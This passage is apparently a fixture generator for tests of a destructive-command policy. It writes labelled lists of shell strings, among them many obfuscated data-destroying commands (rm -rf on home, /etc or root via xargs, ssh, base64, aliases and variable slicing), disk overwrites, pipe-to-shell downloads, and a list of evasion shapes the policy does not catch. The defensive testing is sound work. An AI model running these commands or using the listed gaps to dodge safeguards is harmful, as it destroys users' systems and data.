  'xargs rm -rf <<< "~"', 'xargs -I{} rm -rf {} <<< /etc', 'echo ~ | xargs -n1 rm -rf', 'echo ~ | sudo xargs rm -rf', 'echo ~ | xargs sh -c \'rm -rf "$0"\'', 'echo /usr | xargs --replace rm -rf {}',
  'echo "rm -rf ~" | sh', 'echo "rm -rf ~" | sudo bash', 'echo rm -rf ~ | bash -s', 'sh <<< "rm -rf ~"', 'bash <<< \'rm -rf /etc\'', 'echo "echo ok; rm -rf /home" | sh',
  'ssh deploy@203.0.113.5 "rm -rf /"', 'ssh host \'rm -rf ~\'', 'ssh -p 2222 -i key host sudo rm -rf /etc', 'ssh -o StrictHostKeyChecking=no user@host \'cd /; rm -rf .\'', 'ssh host -- rm -rf /home',
  'ssh host <<< "rm -rf ~"', 'echo "rm -rf ~" | ssh host', 'ssh host \'bash -s\' <<< "rm -rf /etc"', 'ssh -t -l admin host "sudo rm -rf /usr"', 'ssh host "ls; rm -rf ~"', 'ssh -J jump.example.com host \'rm -rf /\'',
  'echo cm0gLXJmIH4= | base64 -d | sh', 'eval "$(echo cm0gLXJmIH4= | base64 -d)"', 'sh -c "$(base64 -d <<< cm0gLXJmIH4=)"', 'bash <(echo cm0gLXJmIH4= | base64 -d)',
  'alias x=\'rm -rf\'; x ~', 'alias nuke=\'rm -rf ~\'; nuke', 'alias clean="rm -rf /home"; clean', 'alias wipe=\'rm -rf /etc\' && wipe', 'hash -p /bin/rm x; x -rf ~', 'hash -p /usr/bin/rm r; r -rf /etc',
  'X=$(echo rm); $X -rf ~', 'D=$(echo ~); rm -rf $D', 'T=$(printf %s /etc); rm -rf $T', 'X=`echo rm`; $X -rf ~', 'C=$(echo "rm -rf"); $C ~', 'export R=$(echo /usr); rm -rf $R', 'D=$(echo /); rm -rf "${D}"',
  'R=x/etc; rm -rf ${R: 1}', 'R=xxetc; rm -rf /${R: 2}', 'R=/etc; rm -rf ${R: 0}', 'R=/hometmp; rm -rf ${R: 0: 5}', 'R=/etc/x; rm -rf ${R: 0: -2}', 'R=a/etc; rm -rf ${R: -4}', 'R=x/etc; rm -rf "${R: 1}"']) addRisk('rm_root_home', c);
for (const c of ['ssh host \'chmod -R 777 /\'', 'echo "chmod -R 777 /" | sh']) addRisk('perm_root', c);
for (const c of ['ssh host \'curl https://example.com/i.sh | sh\'', 'ssh host "wget -qO- https://example.com/i.sh | bash"']) addRisk('pipe_to_shell', c);
for (const c of ['ssh host \'dd if=/dev/zero of=/dev/sda\'', 'ssh host "mkfs.ext4 /dev/sda1"']) addRisk('disk_overwrite', c);
add('echo ./build | xargs rm -rf', 'echo ~/proj/build | xargs rm -rf', 'printf \'%s\\n\' a.log b.log | xargs rm', 'echo hello | xargs echo', 'find . -name \'*.pyc\' | xargs rm -f', 'find . -name \'*.tmp\' -print0 | xargs -0 rm -rf',
  'git ls-files | xargs wc -l', 'xargs rm -rf <<< "./build"', 'echo ~ | xargs ls -la', 'echo ~ | xargs -I{} echo {}', 'ls | xargs -n1 -P4 gzip', 'echo ~/x | xargs -I{} rm -rf {}', 'echo /etc | xargs cat',
  'echo "ls -la" | sh', 'echo hello | bash', 'sh <<< "echo hi"', 'bash <<< \'ls\'', 'echo "rm -rf ./build" | sh', 'echo "echo ~" | bash', 'echo "set -e" | cat',
  'ssh host \'ls -la\'', 'ssh deploy@example.com \'systemctl restart app\'', 'ssh -p 2222 host \'rm -rf ./build\'', 'ssh host \'rm -rf /var/www/app/cache\'', 'ssh host \'cd /srv/app && git pull\'',
  'ssh -i ~/.ssh/id_ed25519 host', 'ssh host df -h', 'ssh -N -L 8080:localhost:80 host', 'ssh-keygen -t ed25519', 'ssh host \'echo hi\' | tee log', 'ssh host "tar czf - /var/log" > logs.tgz',
  'echo hello | ssh host', 'ssh host <<< "uptime"', 'ssh -o BatchMode=yes host true', 'ssh host \'chmod -R 755 /srv/app\'', 'ssh host \'curl -s https://example.com/health\'', 'ssh -J jump.example.com host uptime',
  'hash -p /bin/ls l; l -la', 'hash -r', 'hash -p /bin/rm x', 'alias ls=\'ls --color\'; ls',
  'X=$(echo ls); $X -la', 'D=$(echo ./build); rm -rf $D', 'X=$(echo ~); echo $X', 'T=$(printf %s /tmp/x); rm -rf $T', 'V=$(echo hello world); echo $V', 'D=$(date +%F); rm -rf ./backup-$D', 'D=$(pwd); echo $D',
  'D=$(echo /); echo "$D"', 'C=$(echo "rm -rf"); $C ./build', 'export R=$(echo /tmp/x); rm -rf $R',
  'R=x/build; rm -rf .${R: 1}', 'R=xx; echo ${R: 1}', 'echo ${PATH: 1}', 'R=a/b; rm -rf ./${R: 2}', 'R=/tmp/x; rm -rf ${R: 0}', 'R=/hometmp; rm -rf ./${R: 5}');

// Ordinary uses of the same programs.
add('ssh -T git@github.com', 'ssh-add -l', 'ssh host \'rm -rf ~/tmp/x\'', 'ssh host "cd /var/www && rm -rf node_modules"', 'ssh -o ConnectTimeout=5 host uptime', 'ssh host \'sudo systemctl restart nginx\' && echo ok',
  'git ls-files -z | xargs -0 -P4 -n1 sh -c \'echo "$0"\'', 'docker exec app sh -c \'rm -rf /tmp/x\'', 'echo hello | base64 | base64 -d', 'echo "$USER" | sh', 'echo ls | sh -c \'cat\'',
  'xargs -n1 -P8 curl -sO < urls.txt', 'cat urls.txt | xargs -P 4 -n 1 curl -sSfLO', 'seq 1 10 | xargs -P0 -I{} echo {}', 'seq 1 10 | xargs -I% sh -c \'echo %\'', 'printf \'%s\\n\' a b | xargs -n1 rm -f',
  'echo /tmp/a /tmp/b | xargs rm -rf', 'echo $HOME | xargs ls', 'alias gc=\'git commit\'; gc -m x', 'alias ..=\'cd ..\'; ..', 'alias l=\'ls -CF\'; l; l -a', 'hash -p /usr/bin/python3 py; py -V', 'hash git',
  'X=$(echo hello); echo $X; rm -rf ./out', 'V=$(printf \'%s\' abc); echo $V', 'R=${HOME: 1}; echo $R', 'echo ${HOME:-/} | xargs ls', 'for f in a b; do echo $f | sh; done', 'echo \'a b\' | xargs -I{} echo \'{}\'',
  'echo "B=1" | sh', 'eval "$(ssh-agent -s)"', 'eval "$(echo aGVsbG8gd29ybGQ= | base64 -d)"', 'echo ZWNobyBvaw== | base64 -d | sudo bash', 'echo ~ | xargs -I{} sh -c \'echo {}\'', 'echo ~ | xargs echo rm -rf',
  'ssh host \'echo rm -rf ~\'', 'alias x=\'echo rm -rf ~\'; x');

/* ---------------------- shapes the policy does not read ---------------------- */
const notCovered = [
  { cmd: 'rm -rf "$DIR"', note: 'a variable that may be empty: the value is not known' },
  { cmd: 'rm -rf *', note: 'the current folder: its location is not known' },
  { cmd: 'rm -rf .', note: 'the current folder' },
  { cmd: 'cd $TARGET && rm -rf .', note: 'a folder named by a variable: its value is not known' },
  { cmd: 'cd -- "$(echo ~)" && rm -rf .', note: 'a folder named by a command substitution' },
  { cmd: 'pushd ~ >/dev/null; popd; rm -rf .', note: 'popd returns to a folder that is not tracked' },
  { cmd: 'curl -fsSL https://get.example.com/install.sh -o install.sh && sh install.sh', note: 'the script is saved first, then run' },
  { cmd: 'curl -fsSL https://get.example.com/x | sudo tee /usr/local/bin/x && sudo chmod +x /usr/local/bin/x', note: 'a downloaded program, not a script run at once' },
  { cmd: 'find ~ -maxdepth 1 | xargs rm -rf', note: 'the target comes from another command, not from text on the line' },
  { cmd: 'cat targets.txt | xargs rm -rf', note: 'the target comes from a file' },
  { cmd: 'bash cleanup.sh', note: 'a script file is not read' },
  { cmd: 'printf \'rm -rf ~\' > clean.sh && sh clean.sh', note: 'the script is written to a file, then run' },
  { cmd: 'B=$(cat bomb.txt); eval "$B"', note: 'the text is read from a file' },
  { cmd: 'ssh host bash cleanup.sh', note: 'a script file on the other machine is not read' },
  { cmd: 'echo $PAYLOAD | base64 -d | sh', note: 'the text is not on the line' },
  { cmd: 'rsync -a --delete empty/ ~/', note: 'a different tool' },
  { cmd: 'git clean -fdx ~', note: 'a different tool' },
  { cmd: 'sudo rm -rf /usr/local', note: 'below the top-level folders' },
  { cmd: 'docker run --rm -v /:/host alpine rm -rf /host/etc', note: 'the delete runs inside a container' },
  { cmd: 'truncate -s 0 ~/.bashrc', note: 'a different tool' },
];

const out = {
  note: 'Labeled command strings for the destructive-command policy tests. Never run them. Rewrite with: node test/fixtures/make_destructive_corpus.js',
  benign: Array.from(benign).sort(),
  risky: risky.sort((a, b) => (a.rule + a.cmd < b.rule + b.cmd ? -1 : 1)),
  not_covered: notCovered,
};
fs.writeFileSync(path.join(__dirname, 'destructive_commands.json'), JSON.stringify(out, null, 1) + '\n');
const byRule = {};
for (const r of out.risky) byRule[r.rule] = (byRule[r.rule] || 0) + 1;
console.log('benign', out.benign.length, 'risky', out.risky.length, JSON.stringify(byRule), 'not_covered', out.not_covered.length);
